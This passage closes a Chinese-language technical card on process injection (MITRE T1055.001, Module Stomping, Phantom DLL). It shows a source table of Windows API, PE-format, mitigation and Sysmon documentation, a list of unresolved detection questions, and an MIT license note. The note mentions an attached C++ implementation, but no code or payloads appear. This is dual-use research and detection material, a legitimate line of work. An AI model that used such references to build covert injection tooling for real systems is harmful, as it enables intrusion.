| Microsoft Learn：OpenProcess / Process Security and Access Rights | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openprocess> ；<https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights> | 访问权限位含义；PID 0 返回 `ERROR_INVALID_PARAMETER`；System/CSRSS 与受保护进程返回 `ERROR_ACCESS_DENIED` |
| Microsoft Learn：NtQueryInformationProcess | <https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntqueryinformationprocess> | `ProcessBasicInformation` 返回 `PROCESS_BASIC_INFORMATION` 含 `PebBaseAddress`；由 `ntdll.dll` 导出、需动态解析；返回 `NTSTATUS`，负值表示失败 |
| Microsoft Learn：ReadProcessMemory / WriteProcessMemory | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-readprocessmemory> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory> | 跨进程读写所需权限与字节数输出；区域须整体可访问；短读/短写需显式核对 |
| Microsoft Learn：IsWow64Process2 | <https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-iswow64process2> | 返回 `pProcessMachine` 与 `pNativeMachine`；非 WOW64 时 `pProcessMachine` 为 `IMAGE_FILE_MACHINE_UNKNOWN`；最低客户端 Windows 10 1709 |
| Microsoft Learn：PE Format / PE Header / Section Table | <https://learn.microsoft.com/en-us/windows/win32/debug/pe-format> | `IMAGE_DOS_HEADER.e_lfanew`、`IMAGE_NT_HEADERS64`、`IMAGE_SECTION_HEADER` 的 `VirtualAddress`、`VirtualSize`、`SizeOfRawData`、`PointerToRawData`、`SizeOfImage`、`SectionAlignment` 与导出目录语义 |
| Microsoft Learn：SetProcessMitigationPolicy / Control Flow Guard | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-setprocessmitigationpolicy> ；<https://learn.microsoft.com/en-us/windows/win32/security/control-flow-guard> | `ProcessDynamicCodePolicy`（ACG）禁止生成动态代码或修改现有可执行代码；CFG 对间接调用目标做位图校验 |
| Microsoft Learn：Sysmon 事件 / Sysmon 下载页 | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> ；<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 事件 1/7/8/10/11/25 覆盖范围与字段提示；事件 7 默认禁用、签名异步生成；事件 8 的 `StartModule`/`StartFunction` 为推断值；完整字段用 `sysmon64 -s` 核对 |
| MITRE ATT&CK：T1055 / T1055.001 | <https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1055/001/> | Process Injection 基类与 Dynamic-link Library Injection 子技术定义；本卡按 `LoadLibraryW` 与内存代码页改写两段链路回填 |
| 项目补写（本文与所附源码） | 本卡，R-C2X-24；版本：文档核对稿 | 原创 C++17 单文件实现、配置与日志适配、哈希对照与 Phantom DLL 分支；许可：MIT（项目补写）；取得日期：2026-12-22 |

未在官方文档中取得稳定结论的事项：Sysmon 7/8/10/11/25 在 Module Stomping 与 Phantom DLL 上的精确命中率与误报率、`VirtualProtect(Ex)` 在启用 ACG/CFG/CET/HVCI 目标上的具体返回码与异常形态、Windows 映像节对象缓存对「FreeLibrary 后改磁盘再重载」的复用条件、Phantom 分支对真实带重定位/导入 DLL 的兼容性，以及库内 Sigma 规则 ID 与检测映射条目编号，均**写卡时回填**。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、PE/Win32 结构字段、URL 与 MITRE ATT&CK 编号归各自发布方所有，仅作出处标注与事实核对；第三方文档的完整内容与使用条款以对应 URL 为准。文中不包含真实 C2 地址、令牌、凭据、主机名、用户名与真实恶意 shellcode，示例桩仅为 3 字节无害返回指令。

取得日期：2026-12-22。
